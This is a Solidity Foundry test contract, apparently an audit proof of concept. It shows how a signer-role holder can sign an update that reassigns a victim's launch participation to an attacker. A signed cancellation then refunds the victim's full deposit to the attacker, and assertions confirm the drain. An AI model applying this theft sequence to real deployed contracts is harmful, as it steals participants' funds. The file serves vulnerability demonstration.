// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L08_r2 is ExhibitHarness {
    address attacker = makeAddr("attacker");

    function _victimParticipate() internal {
        _setupLaunchGroup();
        ParticipationRequest memory r = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(r.launchGroupId, r.currency, r.tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // requires a SIGNER_ROLE holder to sign attacker-chosen requests

        _victim(user1);
        _protocol(address(launch));
        _attacker(attacker);
        _attacker(signer); // the signer role produces the malicious signatures
        _measureToken(address(currency));

        _victimParticipate();

        uint256 attackerBefore = currency.balanceOf(attacker);

        // Step 1: signer signs an update moving the victim's participation to a
        // new participation owned by the attacker (userAddress = attacker).
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: "attacker-new-participation-0001",
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sigUpd = _signRequest(abi.encode(upd));

        vm.startPrank(attacker);
        launch.updateParticipation(upd, sigUpd);

        // Step 2: signer signs a cancel for the new participation; attacker cancels
        // and receives the full remaining currency amount of the victim's deposit.
        CancelParticipationRequest memory canc = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: upd.newLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sigCanc = _signRequest(abi.encode(canc));
        launch.cancelParticipation(canc, sigCanc);
        vm.stopPrank();

        uint256 stolen = currency.balanceOf(attacker) - attackerBefore;
        assertTrue(stolen >= 1000 * 10 ** 18, "no funds stolen");

        // Victim's participation is wiped: nothing left to refund or claim.
        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.currencyAmount, 0, "victim participation not drained");
    }
}
